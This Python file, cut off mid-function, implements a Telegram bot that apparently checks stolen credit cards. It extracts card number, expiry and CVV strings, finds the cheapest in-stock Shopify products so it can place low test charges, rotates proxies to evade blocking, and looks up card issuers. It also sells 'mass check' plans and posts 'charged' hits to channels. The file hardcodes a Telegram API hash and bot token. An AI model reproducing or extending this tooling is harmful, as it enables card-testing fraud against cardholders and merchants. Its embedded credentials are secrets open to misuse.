import asyncio, aiohttp, os, random, time, json, re, string
import requests, uuid, base64, hashlib, logging, urllib.parse
import html as _html
from datetime import datetime, timedelta, timezone
from telethon import TelegramClient, events, Button
from telethon.tl.functions.channels import GetParticipantRequest
from telethon.errors import UserNotParticipantError
from urllib.parse import urlparse, quote, urlunparse, unquote, parse_qs

# ---------- CONFIG ----------
API_ID = 26160572
API_HASH = '2763a5f659551d85e6b67e156ebd8b22'
BOT_TOKEN = '9112060167:AAFsbHBJ3_pf0Xnv9cK36QT4svQoqJ_EWOs'
ADMIN_IDS = [5314183851, 7525130604]

BOT_LINK = "https://t.me/Striphiterbot"
BOT_ICON = f'<a href="{BOT_LINK}">[❆]</a>'

DEV_USERNAME     = "Dervel404"
OWNER_USERNAME   = "Dervel404"
SUPPORT_USERNAME = "Dervel404"

HIT_GROUP_ID    = -1004496531699
LOGS_CHANNEL_ID = -1003843879864
CHAT_GROUP_ID   = -1004496531699
AUTO_PIN_CHARGED = True
MAX_USER_PROXIES = 35
MIN_LOW_PRICE_USD = 0.20
MAX_LOW_PRICE_USD = 4.00
PREFERRED_PRICE_SLABS = (
    0.20, 0.40, 0.50, 0.80, 0.89, 1.00, 1.20, 1.40,
    1.80, 2.00, 2.50, 2.80, 3.00, 3.50, 3.80, 4.00
)
SMALL_AMOUNT_MAX  = 4.00
MAX_ERROR_RETRIES = 1
AUTO_BLOCK_STRIKES = 4
SITE_CACHE_TTL     = 300
SITE_CACHE_SWEEP   = 90
REQUEST_TIMEOUT    = 25
START_BROADCAST_TXT = "start_broadcast.txt"
LOCAL_BINS_FILE    = 'bins.json'
PRIVATE_BIN_API_URL = ""

CURRENCY_TO_USD = {
    "USD": 1.0,
    "EUR": 1.08,
    "GBP": 1.27,
    "CAD": 0.72,
    "AUD": 0.65,
    "AED": 0.272,
    "MXN": 0.05,
    "LKR": 0.0033,
    "ISK": 0.0065,
    "THB": 0.028,
    "INR": 0.012,
    "JPY": 0.0066,
    "KRW": 0.00072,
    "SEK": 0.095,
    "NOK": 0.092,
    "DKK": 0.145,
    "CHF": 1.13,
    "NZD": 0.59,
    "SAR": 0.266,
    "BRL": 0.17,
    "ZAR": 0.055,
    "VND": 0.00004,
    "MYR": 0.22,
    "ARS": 0.001,
    "CLP": 0.001,
    "COP": 0.00023,
    "CZK": 0.042,
    "HKD": 0.128,
    "HUF": 0.0026,
    "PKR": 0.0036,
    "PHP": 0.017,
    "RON": 0.21,
    "SGD": 0.74,
    "TWD": 0.031,
    "TRY": 0.028,
    "JOD": 1.41,
}

TLD_CURRENCY_MAP = {
    ".co.uk": "GBP", ".uk": "GBP",
    ".eu": "EUR", ".de": "EUR", ".fr": "EUR", ".es": "EUR", ".fi": "EUR",
    ".it": "EUR", ".nl": "EUR", ".pt": "EUR", ".ie": "EUR", ".be": "EUR",
    ".at": "EUR", ".gr": "EUR",
    ".ca": "CAD",
    ".com.au": "AUD", ".au": "AUD",
    ".co.nz": "NZD", ".nz": "NZD",
    ".ch": "CHF",
    ".dk": "DKK",
    ".se": "SEK",
    ".no": "NOK",
    ".jp": "JPY",
    ".in": "INR",
    ".sg": "SGD",
    ".hk": "HKD",
    ".mx": "MXN",
    ".br": "BRL",
    ".za": "ZAR",
    ".ae": "AED",
    ".sa": "SAR",
    ".my": "MYR",
    ".ph": "PHP",
    ".th": "THB",
    ".kr": "KRW",
    ".tw": "TWD",
    ".tr": "TRY",
}

FORCE_JOIN_CHANNELS = [
    {"id": LOGS_CHANNEL_ID, "name": "Logs",  "url": "https://t.me/powardervel404"},
    {"id": HIT_GROUP_ID,    "name": "Hits",  "url": "https://t.me/dervel40444"},
    {"id": CHAT_GROUP_ID,   "name": "Chats", "url": "https://t.me/dervel40444"},
]

WELCOME_IMAGE_PATH = "start.gif"

PREMIUM_FILE = 'premium.txt'
KEYS_FILE = 'keys.json'
BANNED_FILE = 'banned.txt'
PLANS_FILE = 'plans.json'
FEEDBACK_FILE = 'feedback.json'
BOT_STATUS_FILE = 'bot_status.json'
USER_PLANS_FILE = 'user_plans.json'
CREDITS_FILE = 'credits.json'
PROXY_DIR = 'proxies'
os.makedirs(PROXY_DIR, exist_ok=True)

logging.basicConfig(level=logging.WARNING)
logging.getLogger("telethon.network.connection.connection").setLevel(logging.ERROR)
bot = None

API_URLS = [
    "https://gositekit.onrender.com",
    "https://sitepy-y4md.onrender.com",
    "https://mysite-9b9a.onrender.com",
    "https://tryweb-pay.onrender.com"
]

JSON_LOCK = asyncio.Lock()
KEY_LOCK = asyncio.Lock()

def resolve_actor_id(event):
    try:
        fid = getattr(event, "from_id", None)
        if fid is not None and hasattr(fid, "user_id") and fid.user_id:
            return int(fid.user_id)
    except Exception:
        pass
    try:
        sid = getattr(event, "sender_id", None)
        if sid is not None and int(sid) > 0:
            return int(sid)
    except Exception:
        pass
    try:
        msg = getattr(event, "message", None)
        if msg is not None:
            mfid = getattr(msg, "from_id", None)
            if mfid is not None and hasattr(mfid, "user_id") and mfid.user_id:
                return int(mfid.user_id)
            if getattr(msg, "sender_id", None) and int(msg.sender_id) > 0:
                return int(msg.sender_id)
    except Exception:
        pass
    return getattr(event, "sender_id", 0)

def is_admin(user_id):
    try:
        return int(user_id) in ADMIN_IDS
    except Exception:
        return False

def _escape(s): return _html.escape(str(s), quote=False)

def format_username(username=None, user_id=None, display=None):
    uname = None
    if username:
        uname = str(username).lstrip("@").strip()
        if not re.fullmatch(r"[A-Za-z0-9_]{3,64}", uname): uname = None
    if uname: return f'<a href="https://t.me/{_escape(uname)}">{_escape(uname)}</a>'
    if user_id:
        try: return f'<a href="tg://user?id={int(user_id)}">{_escape(display or "User")}</a>'
        except: pass
    return _escape(display or "User")

def dev_link():     return format_username(username=DEV_USERNAME,     display="Dervel404")
def owner_link():   return format_username(username=OWNER_USERNAME,   display="Dervel404")
def support_link(): return format_username(username=SUPPORT_USERNAME, display="Dervel404")

E = {
    "✅":"5118861066981344121", "❌":"4956337889593000947", "🟢":"5287687594207891363", "🔴":"5287687594207891363",
    "⚠️":"6154263010715111980", "🚫":"4956337889593000947", "⚡":"5456140674028019486", "🔥":"6129418815341077483",
    "💥":"5122933683820430249", "💎":"5287547831677112267", "💰":"4965219701572503640", "👑":"6129792056589031358",
    "🆓":"5116382939571028928", "🎯":"5287547831677112267", "🌟":"5287547831677112267", "⭐":"5456140674028019486",
    "🎀":"5384215445373282968", "🚩":"5350291836378307462", "🏪":"5350291836378307462",
    "👋":"5411285122215332752", "𐓷":"5287547831677112267", "📌":"6154668949549092628", "⚙️":"5339141594471742013",
    "💳":"5447453226498552490", "💠":"5870498447068502918", "📝":"5444860552310457690", "🌐":"6129476453802188018",
    "📊":"4911241630633165627", "📦":"6154668949549092628", "📋":"5217877998937595307", "⏳":"5215327832040811010",
    "🚀":"6129532640564354033", "💡":"6305559611743146203", "📈":"5134457377428341766", "🔢":"5841276284155467413",
    "🔔":"6129652186684070216", "🔍":"5305346287820895195", "⏱️":"6334603778326529773", "📩":"6129479035077531636",
    "👤":"4938653911507534983", "📅":"5251435231256272897", "🔄":"5454245266305604993", "🏦":"6318864007381911770",
    "🌍":"5287292843763713628", "🔗":"5042101437237036298", "📱":"6154589436819541960", "🔐":"5219901967916084168",
    "📢":"6172513793784857602", "👥":"5870684635282814568", "🙂":"5287547831677112267", "🔓":"5219901967916084168",
    "🤍":"5287547831677112267", "👛":"4965219701572503640",
}
def premium_emoji(text):
    if not text: return text
    for e, eid in E.items(): text = text.replace(e, f'<tg-emoji emoji-id="{eid}">{e}</tg-emoji>')
    return text

PLAN_LIMITS = {
    "Free":  {"mass": 0,      "single": True, "proxy": False, "workers": 2},
    "Core":  {"mass": 1000,   "single": True, "proxy": True,  "workers": 6},
    "Elite": {"mass": 5000,   "single": True, "proxy": True,  "workers": 10},
    "Root":  {"mass": 999999, "single": True, "proxy": True,  "workers": 12},
}
VALID_PLANS = ["Core", "Elite", "Root"]

def load_json_file(fp, default=None):
    if default is None: default = {}
    if not os.path.exists(fp): return default
    try:
        with open(fp, 'r', encoding='utf-8') as f: return json.load(f)
    except Exception:
        bak = fp + ".bak"
        if os.path.exists(bak):
            try:
                with open(bak, 'r', encoding='utf-8') as f: return json.load(f)
            except Exception: pass
        return default

def save_json_file(fp, data):
    tmp_fp = f"{fp}.tmp.{uuid.uuid4().hex[:8]}"
    bak_fp = f"{fp}.bak"
    try:
        with open(tmp_fp, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=2)
        if os.path.exists(fp):
            try:
                with open(fp, 'r', encoding='utf-8') as src, open(bak_fp, 'w', encoding='utf-8') as dst:
                    dst.write(src.read())
            except Exception: pass
        os.replace(tmp_fp, fp)
    finally:
        if os.path.exists(tmp_fp):
            try: os.remove(tmp_fp)
            except Exception: pass

def get_bot_status(): return load_json_file(BOT_STATUS_FILE, {'status': 'on'}).get('status', 'on')
def set_bot_status(s): save_json_file(BOT_STATUS_FILE, {'status': s})

def get_file_lines(fp):
    if not os.path.exists(fp): return []
    try:
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f: return [l.strip() for l in f if l.strip()]
    except: return []

def collect_all_bot_user_ids():
    uids = set()
    for fn in os.listdir("."):
        m = re.fullmatch(r"user_(\d+)\.json", fn)
        if m:
            uids.add(int(m.group(1)))
    for fp in (CREDITS_FILE, USER_PLANS_FILE):
        d = load_json_file(fp, {})
        if isinstance(d, dict):
            for k in d.keys():
                if str(k).isdigit():
                    uids.add(int(k))
    for line in get_file_lines(PREMIUM_FILE):
        if line.isdigit():
            uids.add(int(line))
    for a in ADMIN_IDS:
        uids.add(int(a))
    return sorted(uids)

async def broadcast_custom_message_to_users(custom_text):
    clean_msg = (custom_text or "").strip()
    if not clean_msg or bot is None:
        return 0
    uids = collect_all_bot_user_ids()
    formatted = premium_emoji(f"{BOT_ICON} <b>Notice</b>\n────────────\n{_escape(clean_msg)}")
    sent_ok = 0
    for target_uid in uids:
        try:
            await bot.send_message(target_uid, formatted, parse_mode='html', link_preview=False)
            sent_ok += 1
            await asyncio.sleep(0.04)
        except Exception:
            continue
    return sent_ok

def load_banned(): return get_file_lines(BANNED_FILE)
def is_banned(uid): return str(uid) in load_banned()
def load_premium_users(): return get_file_lines(PREMIUM_FILE)
def is_premium(uid): return str(uid) in load_premium_users()

def get_user_plan(user_id):
    if is_admin(user_id): return "Root"
    plans = load_json_file(USER_PLANS_FILE, {})
    uid = str(user_id)
    if uid not in plans: return "Free"
    data = plans[uid]
    exp = data.get("expires_at")
    if exp:
        try:
            if datetime.fromisoformat(exp) < datetime.now():
                del plans[uid]
                save_json_file(USER_PLANS_FILE, plans)
                return "Free"
        except: pass
    return data.get("plan", "Free")

def set_user_plan(user_id, plan, duration_hours=720):
    if plan not in PLAN_LIMITS: return False
    plans = load_json_file(USER_PLANS_FILE, {})
    now_iso = datetime.now().isoformat()
    expires = (datetime.now() + timedelta(hours=float(duration_hours))).isoformat()
    plans[str(user_id)] = {
        "plan": plan,
        "purchased_at": now_iso,
        "expires_at": expires
    }
    save_json_file(USER_PLANS_FILE, plans)
    return True

def get_mass_limit(user_id): return PLAN_LIMITS.get(get_user_plan(user_id), {}).get("mass", 0)
def get_worker_count(user_id): return PLAN_LIMITS.get(get_user_plan(user_id), {}).get("workers", 12)

DEFAULT_CREDITS = 50
def get_credits(user_id):
    if is_admin(user_id) or get_user_plan(user_id) == "Root":
        return 999999999
    c = load_json_file(CREDITS_FILE, {})
    uid = str(user_id)
    if uid not in c:
        c[uid] = DEFAULT_CREDITS
        save_json_file(CREDITS_FILE, c)
    return c[uid]

def set_credits(user_id, amount):
    c = load_json_file(CREDITS_FILE, {})
    c[str(user_id)] = max(0, int(amount))
    save_json_file(CREDITS_FILE, c)

def deduct_credits(user_id, amount=1):
    if is_admin(user_id) or get_user_plan(user_id) == "Root":
        return True
    cur = get_credits(user_id)
    if cur < amount: return False
    set_credits(user_id, cur - amount)
    return True

def get_user_proxy_file(user_id, gate="shopify"): return os.path.join(PROXY_DIR, f"{user_id}_{gate}.txt")
def load_user_proxies(user_id, gate="shopify"): return get_file_lines(get_user_proxy_file(user_id, gate))
def save_user_proxies(user_id, proxies, gate="shopify"):
    with open(get_user_proxy_file(user_id, gate), 'w', encoding='utf-8') as f:
        for p in proxies: f.write(f"{p}\n")
def get_proxies_for_check(user_id, gate="shopify"): return load_user_proxies(user_id, gate)

def generate_key(n=16): return ''.join(random.choices(string.ascii_uppercase + string.digits, k=n))

def extract_cc(text):
    cards = re.findall(r'(\d{15,16})[|:](\d{2})[|:](\d{2,4})[|:](\d{3,4})', text)
    return [f"{c}|{m}|{y}|{cv}" for c, m, y, cv in cards]

def mask_user_id(uid):
    s = str(uid)
    if len(s) <= 6: return s
    return s[:3] + "****" + s[-3:]

BIN_CACHE = {}
LOCAL_BINS_CACHE = None
GLOBAL_SESSION = None
BAD_SITES_CACHE = {}
SITE_STRIKES = {}
GOOD_SITES_SET = set()
SITE_SCAN_COUNTS = {}
HIGH_PRICE_SITES = set()
SITE_PRICE_CACHE = {}
LOW_PRODUCT_CACHE = {}
SITE_RR_CURSOR = 0

BLOCKED_PRODUCT_TERMS = (
    "donation", "tip", "extra", "extras", "add-on", "addon", "add on",
    "shipping protection", "shipinsure", "warranty", "packaging",
    "gift wrap", "free gift", "bundle", "sample"
)

BUILTIN_BINS = {
    "483316": ("VISA", "DEBIT", "CLASSIC", "JPMORGAN CHASE BANK N.A.", "UNITED STATES", "US", "🇺🇸"),
    "531260": ("MASTERCARD", "DEBIT", "STANDARD", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "486796": ("VISA", "DEBIT", "CLASSIC", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "413978": ("VISA", "CREDIT", "CLASSIC", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "515462": ("MASTERCARD", "DEBIT", "STANDARD", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "436572": ("VISA", "DEBIT", "CLASSIC", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "410039": ("VISA", "CREDIT", "CLASSIC", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "511534": ("MASTERCARD", "CREDIT", "STANDARD", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "534416": ("MASTERCARD", "DEBIT", "STANDARD", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "451015": ("VISA", "DEBIT", "CLASSIC", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "601141": ("DISCOVER", "CREDIT", "STANDARD", "DISCOVER FINANCIAL SERVICES", "UNITED STATES", "US", "🇺🇸"),
    "422007": ("VISA", "DEBIT", "CLASSIC", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "539805": ("MASTERCARD", "DEBIT", "STANDARD", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
    "430678": ("VISA", "DEBIT", "CLASSIC", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸"),
}

GOOD_PROXIES_SET = set()
DEAD_PROXIES_SET = set()
BAD_PROXY_STRIKES = {}
PROXY_RR_CURSOR = {}
BG_CACHE_TASK = None

async def get_global_session():
    global GLOBAL_SESSION
    if GLOBAL_SESSION is None or GLOBAL_SESSION.closed:
        GLOBAL_SESSION = aiohttp.ClientSession()
    return GLOBAL_SESSION

def record_good_site(site):
    if site:
        GOOD_SITES_SET.add(site)
        SITE_STRIKES.pop(site, None)
        BAD_SITES_CACHE.pop(site, None)

def register_site_strike(site, hard=False):
    if not site:
        return
    if site in GOOD_SITES_SET and not hard:
        return
    inc = 1 if not hard else 2
    strikes = SITE_STRIKES.get(site, 0) + inc
    SITE_STRIKES[site] = strikes
    if strikes >= AUTO_BLOCK_STRIKES:
        BAD_SITES_CACHE[site] = time.time()

def record_good_proxy(proxy_raw):
    if proxy_raw:
        GOOD_PROXIES_SET.add(proxy_raw)
        DEAD_PROXIES_SET.discard(proxy_raw)
        BAD_PROXY_STRIKES.pop(proxy_raw, None)

def register_bad_proxy(proxy_raw):
    if not proxy_raw:
        return
    strikes = BAD_PROXY_STRIKES.get(proxy_raw, 0) + 1
    BAD_PROXY_STRIKES[proxy_raw] = strikes
    if proxy_raw in GOOD_PROXIES_SET:
        GOOD_PROXIES_SET.discard(proxy_raw)
    if strikes >= 2:
        DEAD_PROXIES_SET.add(proxy_raw)

def pick_smart_proxy(proxies, worker_id, attempt_shift=0):
    if not proxies:
        return None
    working = [p for p in proxies if p not in DEAD_PROXIES_SET and BAD_PROXY_STRIKES.get(p, 0) < 2]
    if not working:
        working = sorted(proxies, key=lambda x: BAD_PROXY_STRIKES.get(x, 0))[:max(1, len(proxies) // 2)]

    good_pool = [p for p in working if p in GOOD_PROXIES_SET]
    cur = PROXY_RR_CURSOR.get(worker_id, worker_id)
    PROXY_RR_CURSOR[worker_id] = cur + 1

    if good_pool and random.random() < 0.85:
        return good_pool[(cur + attempt_shift) % len(good_pool)]
    return working[(cur + attempt_shift) % len(working)]

def _infer_site_currency(site="", data=None):
    if isinstance(data, dict):
        for k in ("currency", "currency_code", "presentment_currency"):
            v = str(data.get(k) or "").strip().upper()
            if re.fullmatch(r"[A-Z]{3}", v):
                return v
    low_s = str(site or "").lower()
    for tld in sorted(TLD_CURRENCY_MAP.keys(), key=len, reverse=True):
        if low_s.endswith(tld):
            return TLD_CURRENCY_MAP[tld]
    return "USD"

def format_price_display(price):
    p_str = str(price or "").replace("$", "").strip()
    if not p_str or "?" in p_str or p_str in ("None", "null", "0", "0.0", "0.00"):
        return "1.20 USD"
    m = re.match(r'^(\d+(?:\.\d+)?)\s*([A-Za-z]{3})$', p_str)
    if m:
        return f"{m.group(1)} {m.group(2).upper()}"
    if re.search(r'\b[A-Za-z]{3}\b', p_str):
        return p_str.upper()
    return f"{p_str} USD"

def extract_usd_price(price, default_currency="USD"):
    p_txt = str(price or "").strip()
    if not p_txt or "?" in p_txt:
        return 0.0
    m = re.search(r'(\d+(?:\.\d+)?)', p_txt)
    if not m:
        return 0.0
    val = float(m.group(1))
    curr_match = re.search(r'\b([A-Za-z]{3})\b', p_txt.upper())
    curr = curr_match.group(1) if curr_match else str(default_currency or "USD").upper()
    rate = CURRENCY_TO_USD.get(curr, 1.0)
    return round(val * rate, 4)

def _is_blocked_product(title, handle, var_title=""):
    hay = f"{title} {handle} {var_title}".lower()
    return any(term in hay for term in BLOCKED_PRODUCT_TERMS)

async def discover_lowest_product_price(site):
    if not site:
        return None
    clean_site = site.rstrip("/")
    cached = LOW_PRODUCT_CACHE.get(clean_site)
    if cached and (time.time() - cached.get("updated", 0)) < 3600:
        return cached

    parsed_url = urlparse(clean_site if clean_site.startswith("http") else "https://" + clean_site)
    origin_base = f"{parsed_url.scheme or 'https'}://{parsed_url.netloc}"
    products_url = f"{origin_base}/products.json?limit=250"
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "application/json,text/plain,*/*",
    }
    lowest = None
    fallback_lowest = None
    try:
        sess = await get_global_session()
        timeout = aiohttp.ClientTimeout(total=7)
        async with sess.get(products_url, headers=headers, timeout=timeout) as resp:
            if resp.status != 200:
                return None
            data = await resp.json(content_type=None)
            items = data.get("products") if isinstance(data, dict) else []
            if not isinstance(items, list):
                return None

            curr_code = _infer_site_currency(clean_site, data if isinstance(data, dict) else None)

            for prod in items:
                title = str(prod.get("title") or "").strip()
                handle = str(prod.get("handle") or "").strip()
                for var in (prod.get("variants") or []):
                    if var.get("available") is False:
                        continue
                    var_title = str(var.get("title") or "").strip()
                    raw_p = str(var.get("price") or "").strip()
                    if not raw_p:
                        continue
                    usd_val = extract_usd_price(raw_p, default_currency=curr_code)
                    if usd_val < MIN_LOW_PRICE_USD:
                        continue
                    var_id = str(var.get("id") or "").strip()
                    has_explicit_curr = bool(re.search(r'\b[A-Za-z]{3}\b', raw_p))
                    raw_label = raw_p.upper() if has_explicit_curr else f"{raw_p} {curr_code}"
                    candidate = {
                        "price_raw": raw_label,
                        "currency": curr_code,
                        "usd": usd_val,
                        "title": title,
                        "handle": handle,
                        "variant_id": var_id,
                        "updated": time.time(),
                    }
                    if not _is_blocked_product(title, handle, var_title):
                        if lowest is None or usd_val < lowest["usd"]:
                            lowest = candidate
                    elif fallback_lowest is None or usd_val < fallback_lowest["usd"]:
                        fallback_lowest = candidate
    except Exception:
        return None

    chosen = lowest or fallback_lowest
    if chosen:
        LOW_PRODUCT_CACHE[clean_site] = chosen
        SITE_PRICE_CACHE[clean_site] = chosen["usd"]
        if chosen["usd"] > MAX_LOW_PRICE_USD:
            HIGH_PRICE_SITES.add(clean_site)
        else:
            HIGH_PRICE_SITES.discard(clean_site)
    return chosen

def pick_smart_site(sites, exclude_sites=None):
    """ফার্স্ট ১–২ রাউন্ডে সব সাইট ঘুরে ভালো সাইটগুলোর পুল তৈরি করে; এরপর ভালো সাইটগুলোকে অগ্রাধিকার দেয় (কোনো ১০–১২ লিমিট ছাড়াই)।"""
    global SITE_RR_CURSOR
    if not sites:
        return None
    excl = exclude_sites or set()
    now = time.time()
    active = [
        s for s in sites
        if s not in excl and (now - BAD_SITES_CACHE.get(s, 0.0)) >= SITE_CACHE_TTL
    ]
    if not active:
        active = [s for s in sites if s not in excl] or list(sites)

    unscanned_first_rounds = [s for s in active if SITE_SCAN_COUNTS.get(s, 0) < 2]
    if unscanned_first_rounds:
        chosen = unscanned_first_rounds[SITE_RR_CURSOR % len(unscanned_first_rounds)]
        SITE_RR_CURSOR += 1
        SITE_SCAN_COUNTS[chosen] = SITE_SCAN_COUNTS.get(chosen, 0) + 1
        return chosen

    good_pool = [s for s in active if s in GOOD_SITES_SET and s not in HIGH_PRICE_SITES]
    if good_pool and random.random() < 0.75:
        chosen = good_pool[SITE_RR_CURSOR % len(good_pool)]
        SITE_RR_CURSOR += 1
        SITE_SCAN_COUNTS[chosen] = SITE_SCAN_COUNTS.get(chosen, 0) + 1
        return chosen

    chosen = active[SITE_RR_CURSOR % len(active)]
    SITE_RR_CURSOR += 1
    SITE_SCAN_COUNTS[chosen] = SITE_SCAN_COUNTS.get(chosen, 0) + 1
    return chosen

async def background_site_cache_worker():
    sem = asyncio.Semaphore(10)

    async def _probe(s):
        async with sem:
            await discover_lowest_product_price(s)

    while True:
        try:
            unscanned = [s for s in SHOPIFY_SITES if s.rstrip("/") not in LOW_PRODUCT_CACHE]
            if unscanned:
                batch = unscanned[:40]
                await asyncio.gather(*[_probe(s) for s in batch], return_exceptions=True)

            await asyncio.sleep(SITE_CACHE_SWEEP)
            now = time.time()
            expired = [s for s, ts in list(BAD_SITES_CACHE.items()) if (now - ts) >= SITE_CACHE_TTL]
            for s in expired:
                BAD_SITES_CACHE.pop(s, None)
                SITE_STRIKES.pop(s, None)
            for p in [k for k, v in BAD_PROXY_STRIKES.items() if v >= 2]:
                BAD_PROXY_STRIKES[p] = 1
        except asyncio.CancelledError:
            break
        except Exception:
            await asyncio.sleep(5)

def format_proxy(p):
    if not p: return None
    p = p.strip()
    if '@' in p: return p
    parts = p.split(':')
    if len(parts) == 4:
        return f"{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    elif len(parts) == 2:
        return p
    return p

async def check_proxy_live(proxy):
    proxy = format_proxy(proxy)
    if not proxy: return False
    scheme = "http"
    if "socks5" in proxy.lower() or proxy.endswith(":1080") or proxy.endswith(":8080"):
        scheme = "socks5"
    proxy_url = f"{scheme}://{proxy}"
    try:
        timeout = aiohttp.ClientTimeout(total=5)
        sess = await get_global_session()
        async with sess.get("https://api.ipify.org?format=json", proxy=proxy_url, timeout=timeout) as resp:
            if resp.status == 200:
                return True
    except Exception:
        pass
    return False

def _detect_brand_from_digits(bn):
    if not bn:
        return "CARD"
    if bn.startswith("4"):
        return "VISA"
    if bn[:2] in ("51", "52", "53", "54", "55"):
        return "MASTERCARD"
    if len(bn) >= 4 and bn[:4].isdigit() and 2221 <= int(bn[:4]) <= 2720:
        return "MASTERCARD"
    if bn[:2] in ("34", "37"):
        return "AMEX"
    if bn.startswith("6011") or bn.startswith("65"):
        return "DISCOVER"
    if len(bn) >= 3 and bn[:3].isdigit() and 644 <= int(bn[:3]) <= 649:
        return "DISCOVER"
    if bn[:2] == "35":
        return "JCB"
    if bn[:2] == "62":
        return "UNIONPAY"
    return "CARD"

def _get_local_bin_map():
    global LOCAL_BINS_CACHE
    if LOCAL_BINS_CACHE is not None:
        return LOCAL_BINS_CACHE
    data = load_json_file(LOCAL_BINS_FILE, {})
    LOCAL_BINS_CACHE = data if isinstance(data, dict) else {}
    return LOCAL_BINS_CACHE

def _parse_bin_payload(d, fallback_brand):
    if isinstance(d, (list, tuple)) and len(d) >= 5:
        brand = str(d[0] or fallback_brand or "CARD").upper().strip()
        ctype = str(d[1] or "CARD").upper().strip()
        level = str(d[2] or "STANDARD").upper().strip()
        bank = str(d[3] or "ISSUER BANK").upper().strip()
        country = str(d[4] or "UNITED STATES").upper().strip()
        ccode = str(d[5] if len(d) > 5 and d[5] else "US").upper().strip()
        flag = str(d[6] if len(d) > 6 and d[6] else "🇺🇸").strip()
        return (brand, ctype, level, bank, country, ccode, flag)

    if not isinstance(d, dict):
        return None

    inner = d.get("data") if isinstance(d.get("data"), dict) else d
    bank_obj = inner.get("bank") if isinstance(inner.get("bank"), dict) else {}
    cnt_obj = inner.get("country") if isinstance(inner.get("country"), dict) else {}

    brand = str(inner.get("brand") or inner.get("scheme") or fallback_brand or "CARD").upper().strip()
    ctype = str(inner.get("type") or "").upper().strip()
    level = str(inner.get("level") or inner.get("category") or inner.get("tier") or "").upper().strip()

    raw_bank = inner.get("bank") if isinstance(inner.get("bank"), str) else (bank_obj.get("name") or inner.get("issuer") or "")
    bank = str(raw_bank or "").upper().strip()

    raw_country = inner.get("country_name") or (inner.get("country") if isinstance(inner.get("country"), str) else "") or cnt_obj.get("name") or ""
    country = str(raw_country or "").upper().strip()

    ccode = str(inner.get("country_code") or cnt_obj.get("alpha2") or "").upper().strip()
    flag = str(inner.get("country_flag") or inner.get("flag") or cnt_obj.get("emoji") or "").strip()

    if not any([ctype, level, bank, country]):
        return None

    return (
        brand or fallback_brand,
        ctype or "CARD",
        level or "STANDARD",
        bank or "ISSUER BANK",
        country or "UNITED STATES",
        ccode or "US",
        flag or "🇺🇸"
    )

async def get_bin_info(card_number):
    digits = re.sub(r'\D', '', str(card_number or ""))
    bn = digits[:6]
    if len(bn) < 6:
        return ("CARD", "CARD", "STANDARD", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸")

    if bn in BIN_CACHE:
        return BIN_CACHE[bn]

    fallback_brand = _detect_brand_from_digits(bn)

    local_map = _get_local_bin_map()
    if bn in local_map:
        parsed_local = _parse_bin_payload(local_map[bn], fallback_brand)
        if parsed_local:
            BIN_CACHE[bn] = parsed_local
            return parsed_local

    if bn in BUILTIN_BINS:
        BIN_CACHE[bn] = BUILTIN_BINS[bn]
        return BUILTIN_BINS[bn]

    to = aiohttp.ClientTimeout(total=6)
    sess = await get_global_session()
    headers = {"User-Agent": "Mozilla/5.0", "Accept": "application/json"}

    if PRIVATE_BIN_API_URL:
        try:
            priv_url = PRIVATE_BIN_API_URL.format(bin=bn)
            async with sess.get(priv_url, headers=headers, timeout=to) as r:
                if r.status == 200:
                    d = await r.json(content_type=None)
                    parsed_priv = _parse_bin_payload(d, fallback_brand)
                    if parsed_priv:
                        BIN_CACHE[bn] = parsed_priv
                        return parsed_priv
        except Exception:
            pass

    endpoints = [
        (f'https://bins.antipublic.cc/bins/{bn}', headers),
        (f'https://data.handyapi.com/bin/{bn}', headers),
        (f'https://lookup.binlist.net/{bn}', {'Accept-Version': '3', 'User-Agent': 'Mozilla/5.0'}),
        (f'https://api.bincheck.io/v1/bin/{bn}', headers),
    ]

    for url, hdrs in endpoints:
        try:
            async with sess.get(url, headers=hdrs, timeout=to) as r:
                if r.status == 200:
                    d = await r.json(content_type=None)
                    parsed = _parse_bin_payload(d, fallback_brand)
                    if parsed:
                        BIN_CACHE[bn] = parsed
                        return parsed
        except Exception:
            continue

    res_fallback = (fallback_brand, "CARD", "STANDARD", "ISSUER BANK", "UNITED STATES", "US", "🇺🇸")
    BIN_CACHE[bn] = res_fallback
    return res_fallback

async def get_checker_mention(user_id):
    try:
        ent = await bot.get_entity(user_id)
        return format_username(username=getattr(ent, "username", None), user_id=user_id, display=getattr(ent, "first_name", None) or "User")
    except Exception: return format_username(user_id=user_id, display=mask_user_id(user_id))

async def save_user_stats(user_id, success=False):
    f = f"user_{user_id}.json"
    async with JSON_LOCK:
        d = load_json_file(f, {})
        d['total_checks'] = d.get('total_checks', 0) + 1
        if success: d['successful_checks'] = d.get('successful_checks', 0) + 1
        save_json_file(f, d)

async def create_user_if_not_exists(user_id, username):
    f = f"user_{user_id}.json"
    async with JSON_LOCK:
        if not os.path.exists(f):
            save_json_file(f, {'user_id': user_id, 'username': username, 'registered_at': datetime.now().isoformat(), 'total_checks': 0, 'successful_checks': 0})

async def check_bot_status(event):
    uid = resolve_actor_id(event)
    return get_bot_status() == 'off' and not is_admin(uid)

async def check_banned(event):
    uid = resolve_actor_id(event)
    return is_banned(uid) and not is_admin(uid)

async def is_user_joined(user_id):
    if is_admin(user_id): return True
    if bot is None: return True
    for ch in FORCE_JOIN_CHANNELS:
        try: await bot(GetParticipantRequest(channel=ch["id"], participant=user_id))
        except UserNotParticipantError: return False
        except Exception: continue
    return True

def get_force_join_keyboard():
    return [
        [Button.url("🔗 Join Logs", FORCE_JOIN_CHANNELS[0]["url"], style="primary")],
        [Button.url("🔗 Join Hits", FORCE_JOIN_CHANNELS[1]["url"], style="primary")],
